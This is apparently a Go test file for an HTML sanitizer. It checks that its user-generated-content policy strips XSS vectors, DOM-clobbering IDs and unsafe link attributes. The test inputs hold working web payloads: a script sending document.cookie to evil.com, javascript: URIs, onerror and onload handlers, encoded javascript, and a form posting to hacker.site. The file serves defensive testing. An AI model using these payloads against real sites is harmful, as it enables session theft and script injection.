package policies_test

import (
	"bufio"
	"io"
	"strings"
	"testing"

	"github.com/empijei/go-html-sanitizer/internal/testutil"
	"github.com/empijei/go-html-sanitizer/policies"
	"github.com/empijei/go-html-sanitizer/sanitize"
)

var inMisc = `<div id="main-content" onclick="stealSessionCookies()">
  <b>This is safe bold text</b><br>
  
  <script type="text/javascript">
    fetch('http://evil.com/log?c=' + document.cookie);
  </script>

  <img src="https://example.com/valid-image.jpg" onload="alert('XSS 1')" alt="A standard 10 cm x 10 cm image">

  <img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' 
          viewBox='0 0 96 96'><rect id='USED' width='50%' height='50%' 
          stroke='red'/><use href='%23USED' x='24' y='24'/></svg>"/>

  <img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAUA
          AAAFCAYAAACNbyblAAAAHElEQVQI12P4//8/w38GIAXDIBKE0DHxgljNBAAO
          9TXL0Y4OHwAAAABJRU5ErkJggg==" alt="Red dot">
  
  <img src="javascript:alert('XSS 2')" alt="Malicious source">

  <table border="1" background="javascript:alert('XSS 3')" onmouseover="crashBrowser()">
    <tr>
      <td>Standard cell</td>
      <td>
        <iframe src="http://malware.site/hidden"></iframe>
        Hidden iframe text
      </td>
    </tr>
  </table>

  <ul style="list-style-type: square; background-image: url('javascript:alert(4)')">
    <li>Item one with a <a href="javascript:void(0)" onfocus="alert('XSS 5')">Bad Link</a></li>
    <li>Item two with an <object data="malware.swf"></object></li>
  </ul>

  <form action="http://hacker.site" method="POST">
    Please enter your data: <input type="text" name="secret_data" value="hidden payload">
  </form>

  <custom-element funky-attr="executeBadStuff()">
    Text inside an unknown, unallowed tag.
  </custom-element>
</div>`

func TestBase(t *testing.T) {
	b := policies.Base()
	b.Allow["a"] = sanitize.Attributes{"href": sanitize.AnyValue}
	p := b.MustBuild()
	// Base discards script/style/template subtrees and validates URIs out of the box.
	got := p.SanitizeString(`<script>secret()</script><style>body{}</style><template><a href="https://evil.com">x</a></template><a href="javascript:void(0)">bad</a><a href="https://example.com">ok</a>`)
	testutil.Equal(t, `<a>bad</a><a href="https://example.com">ok</a>`, got)
}

func TestUGC(t *testing.T) {
	ugcp := policies.UserGeneratedContent().MustBuild()
	got := ugcp.SanitizeString(inMisc)
	want := `<div id="user-content-main-content">
<b>This is safe bold text</b><br/>
<img src="https://example.com/valid-image.jpg" alt="A standard 10 cm x 10 cm image" crossorigin="anonymous"/>
<img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAUA
AAAFCAYAAACNbyblAAAAHElEQVQI12P4//8/w38GIAXDIBKE0DHxgljNBAAO
9TXL0Y4OHwAAAABJRU5ErkJggg==" alt="Red dot" crossorigin="anonymous"/>
<table>
<tbody><tr>
<td>Standard cell</td>
<td>
Hidden iframe text
</td>
</tr>
</tbody></table>
<ul>
<li>Item one with a Bad Link</li>
<li>Item two with an </li>
</ul>
Please enter your data: 
Text inside an unknown, unallowed tag.
</div>
`
	testutil.Equal(t, want, stripWhitespace(got))
}

func TestUGCGeneratedPayloads(t *testing.T) {
	b := policies.UserGeneratedContent()
	b.ModifyAttributes = nil
	b.Must = nil
	ugcp := b.MustBuild()

	t.Run("simple onerror", func(t *testing.T) {
		testutil.Equal(t, `<img src="x"/>`, ugcp.SanitizeString(`<img src=x onerror="alert(1)">`))
	})

	t.Run("javascript protocol in href", func(t *testing.T) {
		testutil.Equal(t, `<a>Click me</a>`, ugcp.SanitizeString(`<a href="javascript:alert(1)">Click me</a>`))
	})

	t.Run("script tag removal", func(t *testing.T) {
		testutil.Equal(t, ``, ugcp.SanitizeString(`<script>alert(1)</script>`))
	})

	t.Run("svg onload", func(t *testing.T) {
		testutil.Equal(t, ``, ugcp.SanitizeString(`<svg/onload=alert(1)>`))
	})

	t.Run("encoded javascript protocol", func(t *testing.T) {
		testutil.Equal(t, `<a>Click</a>`, ugcp.SanitizeString(`<a href="&#106;avascript:alert(1)">Click</a>`))
	})

	t.Run("malformed tag", func(t *testing.T) {
		testutil.Equal(t, ``, ugcp.SanitizeString(`<img src=x onerror=alert(1) //`))
	})

	t.Run("onclick handler", func(t *testing.T) {
		testutil.Equal(t, `<div>Click</div>)`, ugcp.SanitizeString(`<div utton onclick="alert(1)">Click</div>)`))
	})
}

func TestUGCCriticalRegressions(t *testing.T) {
	ugcp := policies.UserGeneratedContent().MustBuild()

	t.Run("duplicate rel attributes cannot bypass rel enforcement", func(t *testing.T) {
		got := ugcp.SanitizeString(`<a href="https://example.com" rel="opener" rel="x">link</a>`)
		testutil.Equal(t, `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`, got)
	})

	t.Run("invalid or malformed rel values cannot strip required defaults", func(t *testing.T) {
		t.Parallel()
		cases := []struct {
			name string
			in   string
			want string
		}{
			{
				name: "unknown token",
				in:   `<a href="https://example.com" rel="invalid">link</a>`,
				want: `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "whitespace only",
				in:   `<a href="https://example.com" rel="   ">link</a>`,
				want: `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "opener token stripped",
				in:   `<a href="https://example.com" rel="opener">link</a>`,
				want: `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "mixed valid and invalid tokens",
				in:   `<a href="https://example.com" rel="  external invalid NOFOLLOW  ">link</a>`,
				want: `<a href="https://example.com" rel="external NOFOLLOW noreferrer ugc" target="_blank">link</a>`,
			},
			{
				name: "excessive repeated tokens",
				in:   `<a href="https://example.com" rel="` + strings.Repeat("external ", 40) + `">link</a>`,
				want: `<a href="https://example.com" rel="external nofollow noreferrer ugc" target="_blank">link</a>`,
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				testutil.Equal(t, tc.want, ugcp.SanitizeString(tc.in))
			})
		}
	})

	t.Run("duplicate href and target attributes respect first attribute", func(t *testing.T) {
		got := ugcp.SanitizeString(`<a href="https://example.com" href="/relative">ext</a>`)
		testutil.Equal(t, `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">ext</a>`, got)

		got = ugcp.SanitizeString(`<a href="/relative" href="https://example.com">rel</a>`)
		testutil.Equal(t, `<a href="/relative" rel="nofollow noreferrer ugc">rel</a>`, got)

		got = ugcp.SanitizeString(`<a href="https://example.com" target="_top" target="_self">ext</a>`)
		testutil.Equal(t, `<a href="https://example.com" target="_blank" rel="nofollow noreferrer ugc">ext</a>`, got)
	})

	t.Run("svg void element with children does not wipe document", func(t *testing.T) {
		got := ugcp.SanitizeString(`<p>before</p><svg><wbr>x</wbr></svg><p>after</p>`)
		testutil.Equal(t, `<p>before</p><p>after</p>`, got)

		// <br> is an HTML5 foreign-content breakout tag, so it closes <svg> and renders in HTML.
		got = ugcp.SanitizeString(`<p>before</p><svg><br>x</br></svg><p>after</p>`)
		testutil.Equal(t, `<p>before</p><br/>x<br/><p>after</p>`, got)
	})

	t.Run("marquee scope marker is removed instead of unwrapped", func(t *testing.T) {
		testutil.Equal(t, `<p></p>`, ugcp.SanitizeString(`<p><marquee><div>x</div></marquee></p>`))
		testutil.Equal(t, `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank"></a>`,
			ugcp.SanitizeString(`<a href="https://example.com"><marquee><a href="https://other.example">x</a></marquee></a>`))
	})

	t.Run("malformed http/https URLs do not trigger target=_blank injection", func(t *testing.T) {
		for _, in := range []string{`<area href="https://user@">`, `<area href="https://[::1">`} {
			got := ugcp.SanitizeString(in)
			testutil.Equal(t, false, strings.Contains(got, `target="_blank"`))
		}
	})
}

func TestUGCHighRegressions(t *testing.T) {
	ugcp := policies.UserGeneratedContent().MustBuild()

	t.Run("protocol-relative and whitespace-padded URLs rejected", func(t *testing.T) {
		testutil.Equal(t, `link`, ugcp.SanitizeString(`<a href="//example.com/path">link</a>`))
		testutil.Equal(t, `link`, ugcp.SanitizeString(`<a href="///example.com/path">link</a>`))
		testutil.Equal(t, `link`, ugcp.SanitizeString(`<a href="  https://example.com/path  ">link</a>`))
		testutil.Equal(t, `link`, ugcp.SanitizeString(`<a href="&#9;https://example.com/path">link</a>`))
		testutil.Equal(t, ``, ugcp.SanitizeString(`<img src="//example.com/img.png">`))
		testutil.Equal(t, `<a href="/local/path" rel="nofollow noreferrer ugc">ok</a>`, ugcp.SanitizeString(`<a href="/local/path">ok</a>`))
	})

	t.Run("DOM clobbering IDs and map names are prefixed idempotently", func(t *testing.T) {
		in := `<a id="location" href="https://example.com">x</a><map name="cookie"><area href="https://example.com" shape="default"></map><img src="https://example.com/a.png" usemap="#cookie"><table><tbody><tr><th id="h1">H</th><td headers="h1">D</td></tr></tbody></table>`
		first := ugcp.SanitizeString(in)
		want := `<a href="https://example.com" id="user-content-location" rel="nofollow noreferrer ugc" target="_blank">x</a><map name="user-content-cookie"><area href="https://example.com" shape="default" rel="nofollow noreferrer ugc" target="_blank"/></map><img src="https://example.com/a.png" usemap="#user-content-cookie" crossorigin="anonymous"/><table><tbody><tr><th id="user-content-h1">H</th><td headers="user-content-h1">D</td></tr></tbody></table>`
		testutil.Equal(t, want, first)
		// Second pass must be idempotent (no double prefix).
		testutil.Equal(t, want, ugcp.SanitizeString(first))
	})

	t.Run("UserGeneratedContent builders do not share mutable inner maps", func(t *testing.T) {
		b1 := policies.UserGeneratedContent()
		b2 := policies.UserGeneratedContent()

		// Mutate b1's global and image attribute maps aggressively.
		b1.Allow[sanitize.AllTags]["data-custom"] = sanitize.AnyValue
		b1.Allow["img"]["data-img"] = sanitize.AnyValue
		delete(b1.Allow, "a")
		delete(b1.Allow, "img")

		p1 := b1.MustBuild()
		p2 := b2.MustBuild()

		// Deleting tags from b1.Allow disables them even though they remain in b1.Must.
		testutil.Equal(t, `link`, p1.SanitizeString(`<a href="https://example.com">link</a><img src="https://example.com/a.png">`))

		// p2 must remain completely unaffected.
		got := p2.SanitizeString(`<p data-custom="x">hi</p><img src="https://example.com/a.png" data-img="y">`)
		testutil.Equal(t, `<p>hi</p><img src="https://example.com/a.png" crossorigin="anonymous"/>`, got)
	})

	t.Run("modifier helpers auto-allow enforced attributes", func(t *testing.T) {
		b := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{
				"iframe": {"src": sanitize.AnyValue, "srcdoc": sanitize.AnyValue},
				"video":  {"src": sanitize.AnyValue},
			},
			URIs: policies.NewURIs(),
		}
		// Notice "sandbox" and "crossorigin" were not manually added to Allow.
		policies.AddIFrameSandbox(b, policies.SandboxAllowForms)
		policies.AddCrossOrigin(b)
		p := b.MustBuild()

		got := p.SanitizeString(`<iframe src="https://example.com" srcdoc="<b>x</b>"></iframe><video src="https://example.com/v.mp4"></video>`)
		testutil.Equal(t, `<iframe src="https://example.com" sandbox="allow-forms"></iframe><video src="https://example.com/v.mp4" crossorigin="anonymous"></video>`, got)
	})

	t.Run("meter accepts decimal floats and rejects unicode numerals", func(t *testing.T) {
		testutil.Equal(t, `<meter value="0.5"></meter>`, ugcp.SanitizeString(`<meter value="0.5"></meter>`))
		testutil.Equal(t, `<meter></meter>`, ugcp.SanitizeString(`<meter value="Ⅻ"></meter>`))
	})

	t.Run("AddIFrameSandbox and AddCrossOrigin fail closed regardless of call order", func(t *testing.T) {
		b := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{},
			URIs:  policies.NewURIs(),
		}
		// Called BEFORE adding tags to b.Allow.
		policies.AddIFrameSandbox(b)
		policies.AddCrossOrigin(b)
		// Tags are NOT enabled merely by calling modifier helpers.
		pBefore := b.MustBuild()
		testutil.Equal(t, ``, pBefore.SanitizeString(`<iframe src="https://example.com"></iframe><img src="https://example.com/a.png">`))

		// Now enable tags without mentioning "sandbox" or "crossorigin".
		b.Allow["iframe"] = sanitize.Attributes{"src": sanitize.AnyValue}
		b.Allow["img"] = sanitize.Attributes{"src": sanitize.AnyValue}
		pAfter := b.MustBuild()
		testutil.Equal(t, `<iframe src="https://example.com" sandbox=""></iframe><img src="https://example.com/a.png" crossorigin="anonymous"/>`,
			pAfter.SanitizeString(`<iframe src="https://example.com"></iframe><img src="https://example.com/a.png">`))

		// Tightening sandbox when an older sandbox filter already existed must not strip sandbox.
		b2 := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{
				"iframe": {
					"src":     sanitize.AnyValue,
					"sandbox": func(v string) bool { return v == "allow-forms" },
				},
			},
			URIs: policies.NewURIs(),
		}
		policies.AddIFrameSandbox(b2)
		p2 := b2.MustBuild()
		testutil.Equal(t, `<iframe src="https://example.com" sandbox=""></iframe>`,
			p2.SanitizeString(`<iframe src="https://example.com" sandbox="allow-forms"></iframe>`))
	})

	t.Run("AddRel with custom values and AddTarget on mailto", func(t *testing.T) {
		b := policies.UserGeneratedContent()
		policies.AddRel(b, "custom-rel")
		p := b.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" rel="nofollow noreferrer ugc custom-rel" target="_blank">x</a>`,
			p.SanitizeString(`<a href="https://example.com" rel="opener">x</a>`))
		// mailto: links must not get target="_blank".
		testutil.Equal(t, `<a href="mailto:user@example.com" rel="nofollow noreferrer ugc custom-rel">mail</a>`,
			p.SanitizeString(`<a href="mailto:user@example.com">mail</a>`))

		// Space-separated and blank vals must be tokenized and deduplicated cleanly.
		bSpace := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{"a": {"href": sanitize.AnyValue}},
			URIs:  policies.NewURIs(),
		}
		policies.AddRel(bSpace, "nofollow  custom-tok", "  ", "NOFOLLOW")
		pSpace := bSpace.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" rel="nofollow custom-tok">x</a>`,
			pSpace.SanitizeString(`<a href="https://example.com" rel="nofollow">x</a>`))

		// Blank-only vals fall back to default rel tokens.
		bBlank := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{"a": {"href": sanitize.AnyValue}},
			URIs:  policies.NewURIs(),
		}
		policies.AddRel(bBlank, "", "   ")
		pBlank := bBlank.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" rel="nofollow noreferrer ugc">x</a>`,
			pBlank.SanitizeString(`<a href="https://example.com">x</a>`))

		// Built policy must not read or race with original builder's maps during Sanitize.
		base := policies.UserGeneratedContent()
		built := base.MustBuild()
		done := make(chan struct{})
		go func() {
			defer close(done)
			for range 100 {
				base.Allow["a"]["rel"] = sanitize.AnyValue
				delete(base.Allow["a"], "rel")
			}
		}()
		for range 100 {
			got := built.SanitizeString(`<a href="https://example.com" rel="external opener">x</a>`)
			testutil.Equal(t, `<a href="https://example.com" rel="external nofollow noreferrer ugc" target="_blank">x</a>`, got)
		}
		<-done
	})

	t.Run("AddRel and AddTarget configure eagerly and AddTarget can be disabled by deleting target", func(t *testing.T) {
		// Enabling <link href> without an explicit "rel" rule and calling AddRel
		// must NOT allow attacker-controlled rel="stylesheet" or rel="preload".
		bLink := policies.Base()
		bLink.Allow["link"] = sanitize.Attributes{"href": sanitize.AnyValue}
		policies.AddRel(bLink)
		pLink := bLink.MustBuild()
		testutil.Equal(t, `<link href="https://evil.example/a.css" rel="nofollow noreferrer ugc"/>`,
			pLink.SanitizeString(`<link href="https://evil.example/a.css" rel="stylesheet preload">`))

		// Calling AddRel and AddTarget when tags are not in b.Allow must not enable them.
		bEmpty := policies.Base()
		policies.AddRel(bEmpty)
		policies.AddTarget(bEmpty)
		pEmpty := bEmpty.MustBuild()
		testutil.Equal(t, `x`, pEmpty.SanitizeString(`<a href="https://example.com">x</a>`))

		// Calling AddRel and AddTarget after enabling "a" enforces rel and target.
		bAfter := policies.Base()
		bAfter.Allow["a"] = sanitize.Attributes{"href": sanitize.AnyValue}
		policies.AddRel(bAfter)
		policies.AddTarget(bAfter)
		pAfter := bAfter.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" rel="nofollow noreferrer ugc" target="_blank">x</a>`,
			pAfter.SanitizeString(`<a href="https://example.com" rel="stylesheet external">x</a>`))
		testutil.Equal(t, `<a href="/local" rel="nofollow noreferrer ugc">x</a>`,
			pAfter.SanitizeString(`<a href="/local" target="_top">x</a>`))

		// Calling AddRel after enabling "a" with a custom "rel" filter preserves
		// user tokens matching the custom filter and strips disallowed tokens.
		bCustom := policies.Base()
		bCustom.Allow["a"] = sanitize.Attributes{
			"href": sanitize.AnyValue,
			"rel":  func(v string) bool { return v == "external" },
		}
		policies.AddRel(bCustom)
		pCustom := bCustom.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" rel="external nofollow noreferrer ugc">ok</a>`,
			pCustom.SanitizeString(`<a href="https://example.com" rel="external author">ok</a>`))
		testutil.Equal(t, `<a href="https://example.com" rel="nofollow noreferrer ugc">stripped</a>`,
			pCustom.SanitizeString(`<a href="https://example.com" rel="author">stripped</a>`))

		// Deleting "target" from b.Allow["a"] on UserGeneratedContent disables
		// target="_blank" injection while preserving rel and id prefixing.
		bNoTarget := policies.UserGeneratedContent()
		delete(bNoTarget.Allow["a"], "target")
		pNoTarget := bNoTarget.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" id="user-content-top" rel="nofollow noreferrer ugc">ok</a>`,
			pNoTarget.SanitizeString(`<a id="top" href="https://example.com" target="_blank">ok</a>`))
	})

	t.Run("FreeText alt and title allow apostrophes quotes and ampersands", func(t *testing.T) {
		got := ugcp.SanitizeString(`<img src="https://example.com/a.png" alt="Alice's &quot;Q&amp;A&quot; dog"><p title="R&amp;D 'note'">hi</p><p title="bad<tag>">no</p>`)
		testutil.Equal(t, `<img src="https://example.com/a.png" alt="Alice&#39;s &#34;Q&amp;A&#34; dog" crossorigin="anonymous"/><p title="R&amp;D &#39;note&#39;">hi</p><p>no</p>`, got)
	})

	t.Run("UTF-8 IRIs and uppercase schemes are allowed while BiDi and padding are rejected", func(t *testing.T) {
		testutil.Equal(t, `<a href="https://en.wikipedia.org/wiki/Café" rel="nofollow noreferrer ugc" target="_blank">wiki</a>`,
			ugcp.SanitizeString(`<a href="https://en.wikipedia.org/wiki/Café">wiki</a>`))
		testutil.Equal(t, `<a href="/wiki/München" rel="nofollow noreferrer ugc">city</a>`,
			ugcp.SanitizeString(`<a href="/wiki/München">city</a>`))
		testutil.Equal(t, `<a href="HTTPS://example.com" rel="nofollow noreferrer ugc" target="_blank">up</a>`,
			ugcp.SanitizeString(`<a href="HTTPS://example.com">up</a>`))
		testutil.Equal(t, `bidi`,
			ugcp.SanitizeString("<a href=\"https://example.com/\u202e\">bidi</a>"))
		testutil.Equal(t, `pad`,
			ugcp.SanitizeString(`<a href=" HTTPS://example.com ">pad</a>`))
	})

	t.Run("img and table width and height are bounded", func(t *testing.T) {
		in := `<img src="https://example.com/a.png" width="10000" height="100%"><img src="https://example.com/b.png" width="10001" height="101%">` +
			`<table width="0%" height="0"><colgroup span="1" width="500"><col span="1" width="50%"></colgroup><tbody><tr><th width="999999999" height="-1">H</th><td width="100%" height="10000">D</td></tr></tbody></table>`
		want := `<img src="https://example.com/a.png" width="10000" height="100%" crossorigin="anonymous"/><img src="https://example.com/b.png" crossorigin="anonymous"/>` +
			`<table width="0%" height="0"><colgroup span="1" width="500"><col span="1" width="50%"/></colgroup><tbody><tr><th>H</th><td width="100%" height="10000">D</td></tr></tbody></table>`
		testutil.Equal(t, want, ugcp.SanitizeString(in))
	})

	t.Run("PrefixIDs covers all DOM-clobbering name tags and validates prefix", func(t *testing.T) {
		b := &sanitize.PolicyBuilder{
			Allow: sanitize.Filter{
				"a":        {"name": sanitize.AnyValue},
				"img":      {"src": sanitize.AnyValue, "name": sanitize.AnyValue},
				"form":     {"name": sanitize.AnyValue},
				"iframe":   {"src": sanitize.AnyValue, "name": sanitize.AnyValue},
				"object":   {"name": sanitize.AnyValue},
				"embed":    {"name": sanitize.AnyValue},
				"input":    {"name": sanitize.AnyValue},
				"button":   {"name": sanitize.AnyValue},
				"select":   {"name": sanitize.AnyValue},
				"textarea": {"name": sanitize.AnyValue},
				"fieldset": {"name": sanitize.AnyValue},
				"output":   {"name": sanitize.AnyValue},
			},
			URIs: policies.NewURIs(),
		}
		policies.PrefixIDs(b, "uc_")
		p := b.MustBuild()
		got := p.SanitizeString(`<a name="loc">a</a><img src="https://example.com/a.png" name="cookie"><form name="f"><input name="action"><button name="submit">b</button><select name="elements"></select><textarea name="t"></textarea><fieldset name="fs"></fieldset><output name="o"></output></form><iframe src="https://example.com" name="fr"></iframe><object name="o"></object><embed name="e">`)
		testutil.Equal(t, `<a name="uc_loc">a</a><img src="https://example.com/a.png" name="uc_cookie"/><form name="uc_f"><input name="uc_action"/><button name="uc_submit">b</button><select name="uc_elements"></select><textarea name="uc_t"></textarea><fieldset name="uc_fs"></fieldset><output name="uc_o"></output></form><iframe src="https://example.com" name="uc_fr"></iframe><object name="uc_o"></object><embed name="uc_e"/>`, got)

		// Underscore prefix must remain compatible with UserGeneratedContent map.name and td.headers.
		ub := policies.UserGeneratedContent()
		ub.ModifyAttributes = nil
		policies.PrefixIDs(ub, "uc_")
		u := ub.MustBuild()
		got = u.SanitizeString(`<map name="m1"></map><table><tbody><tr><td headers="h1">x</td></tr></tbody></table>`)
		testutil.Equal(t, `<map name="uc_m1"></map><table><tbody><tr><td headers="uc_h1">x</td></tr></tbody></table>`, got)

		// Empty prefix defaults to DefaultIDPrefix and succeeds.
		bDef := policies.Base()
		policies.PrefixIDs(bDef, "")
		testutil.NoError(t, func() error { _, err := bDef.Build(); return err }())

		// Invalid prefixes must fail Build() rather than silently unwrapping <map>.
		for _, bad := range []string{"bad prefix", "bad:prefix", "bad.prefix", "bad<prefix"} {
			bb := policies.Base()
			policies.PrefixIDs(bb, bad)
			_, err := bb.Build()
			testutil.True(t, err != nil)
		}
	})

	t.Run("modifier helpers handle nil builder without panicking", func(t *testing.T) {
		t.Parallel()
		policies.AddIFrameSandbox(nil)
		policies.AddCrossOrigin(nil)
		policies.AddTarget(nil)
		policies.AddRel(nil)
		policies.PrefixIDs(nil, "x-")
	})

	t.Run("table span attributes reject negative and unbounded integers", func(t *testing.T) {
		testutil.Equal(t, `<table><tbody><tr><td colspan="2" rowspan="3">x</td></tr></tbody></table>`,
			ugcp.SanitizeString(`<table><tbody><tr><td colspan="2" rowspan="3">x</td></tr></tbody></table>`))
		testutil.Equal(t, `<table><tbody><tr><td>x</td></tr></tbody></table>`,
			ugcp.SanitizeString(`<table><tbody><tr><td colspan="-1" rowspan="999999">x</td></tr></tbody></table>`))
	})

	t.Run("Allow* builder functions return fresh independent maps", func(t *testing.T) {
		imgsA := policies.AllowImages()
		imgsA["img"]["extra"] = sanitize.AnyValue
		imgsB := policies.AllowImages()
		_, leaked := imgsB["img"]["extra"]
		testutil.Equal(t, false, leaked)

		r1 := policies.DefaultRemove()
		delete(r1, "script")
		r2 := policies.DefaultRemove()
		_, hasScript := r2["script"]
		testutil.Equal(t, true, hasScript)
	})

	t.Run("blockquote and q do not require cite", func(t *testing.T) {
		testutil.Equal(t, `<blockquote>hello</blockquote><q>quote</q>`,
			ugcp.SanitizeString(`<blockquote>hello</blockquote><q>quote</q>`))
		testutil.Equal(t, `<blockquote cite="https://example.com">hello</blockquote><q cite="https://example.com">quote</q>`,
			ugcp.SanitizeString(`<blockquote cite="https://example.com">hello</blockquote><q cite="https://example.com">quote</q>`))
		testutil.Equal(t, `<blockquote>hello</blockquote><q>quote</q>`,
			ugcp.SanitizeString(`<blockquote cite="javascript:alert(1)">hello</blockquote><q cite="javascript:alert(1)">quote</q>`))
	})

	t.Run("clearing or replacing ModifyAttributes removes prior modifiers", func(t *testing.T) {
		// Clearing ModifyAttributes and calling PrefixIDs must NOT revive AddRel or AddTarget.
		bPrefix := policies.UserGeneratedContent()
		bPrefix.ModifyAttributes = nil
		delete(bPrefix.Must["a"], "rel")
		policies.PrefixIDs(bPrefix, "uc_")
		pPrefix := bPrefix.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" id="uc_x">link</a>`,
			pPrefix.SanitizeString(`<a id="x" href="https://example.com">link</a>`))

		// Clearing ModifyAttributes and calling AddRel injects ONLY rel (no target).
		bRel := policies.UserGeneratedContent()
		bRel.ModifyAttributes = nil
		policies.AddRel(bRel, "nofollow")
		pRel := bRel.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" rel="nofollow">link</a>`,
			pRel.SanitizeString(`<a href="https://example.com">link</a>`))

		// Deleting "a" from ModifyAttributes and calling AddRel injects ONLY new rel on <a>,
		// while <area> retains original UGC defaults (rel + target).
		bDel := policies.UserGeneratedContent()
		delete(bDel.ModifyAttributes, "a")
		policies.AddRel(bDel, "nofollow")
		pDel := bDel.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" rel="nofollow">link</a><area href="https://example.com" shape="default" rel="nofollow noreferrer ugc" target="_blank"/>`,
			pDel.SanitizeString(`<a href="https://example.com">link</a><area href="https://example.com" shape="default">`))

		// Clearing ModifyAttributes and calling AddTarget injects ONLY target (no rel).
		bTarget := policies.UserGeneratedContent()
		bTarget.ModifyAttributes = nil
		delete(bTarget.Must["a"], "rel")
		policies.AddTarget(bTarget)
		pTarget := bTarget.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" target="_blank">link</a>`,
			pTarget.SanitizeString(`<a href="https://example.com">link</a>`))

		// Clone isolation when clearing ModifyAttributes on the clone.
		orig := policies.UserGeneratedContent()
		cp := orig.Clone()
		cp.ModifyAttributes = nil
		delete(cp.Must["a"], "rel")
		policies.PrefixIDs(cp, "cp_")
		pOrig := orig.MustBuild()
		pCp := cp.MustBuild()
		testutil.Equal(t, `<a href="https://example.com" id="user-content-x" rel="nofollow noreferrer ugc" target="_blank">link</a>`,
			pOrig.SanitizeString(`<a id="x" href="https://example.com">link</a>`))
		testutil.Equal(t, `<a href="https://example.com" id="cp_x">link</a>`,
			pCp.SanitizeString(`<a id="x" href="https://example.com">link</a>`))
	})

	t.Run("sanitize stabilizes on regression corpus", func(t *testing.T) {
		for _, in := range []string{
			"<A href=0\v href>",
			"<A href=\"\t00\">",
			"<H1><A><H1>",
			"<sVG 00><BR>0",
		} {
			first := ugcp.SanitizeString(in)
			second := ugcp.SanitizeString(first)
			third := ugcp.SanitizeString(second)
			testutil.Equal(t, second, third)
		}
	})
}

func BenchmarkUGC_Sanitize(b *testing.B) {
	ugcp, err := policies.UserGeneratedContent().Build()
	if err != nil {
		b.Fatal(err)
	}
	in := strings.NewReader(inMisc)
	b.ResetTimer()
	for b.Loop() {
		got := ugcp.Sanitize(io.Discard, in)
		_ = got
		in.Reset(inMisc)
	}
}

func stripWhitespace(input string) string {
	var result strings.Builder
	scanner := bufio.NewScanner(strings.NewReader(input))
	for scanner.Scan() {
		line := strings.TrimLeft(scanner.Text(), " \n\t\v\f\r")
		if line == "" {
			continue
		}
		result.WriteString(line)
		result.WriteRune('\n')
	}

	return result.String()
}

func TestAttributeModifiers(t *testing.T) {
	b := &sanitize.PolicyBuilder{
		Allow: sanitize.Filter{
			"iframe": {"src": sanitize.AnyValue, "sandbox": sanitize.AnyValue},
			"a":      {"href": sanitize.AnyValue, "rel": sanitize.AnyValue, "target": sanitize.AnyValue},
		},
		URIs: policies.NewURIs(),
	}

	policies.AddIFrameSandbox(b, policies.SandboxAllowForms)
	policies.AddRel(b)
	policies.AddTarget(b)
	p := b.MustBuild()

	in := `<a href="https://trusted.dev/1" rel="custom noopener noreferrer">text</a>
<a href="https://trusted.dev/2" target="bad">text</a>
<iframe src="https://alsotrusted.org/3" sandbox="allow-downloads"></iframe>
<iframe src="https://alsotrusted.org/4"></iframe>
<iframe src="https://alsotrusted.org/5" sandbox="allow-forms"></iframe>
`
	got := p.SanitizeString(in)
	want := `<a href="https://trusted.dev/1" rel="custom noopener noreferrer nofollow ugc" target="_blank">text</a>
<a href="https://trusted.dev/2" target="_blank" rel="nofollow noreferrer ugc">text</a>
<iframe src="https://alsotrusted.org/3" sandbox="allow-forms"></iframe>
<iframe src="https://alsotrusted.org/4" sandbox="allow-forms"></iframe>
<iframe src="https://alsotrusted.org/5" sandbox="allow-forms"></iframe>
`
	testutil.Equal(t, want, stripWhitespace(got))
}
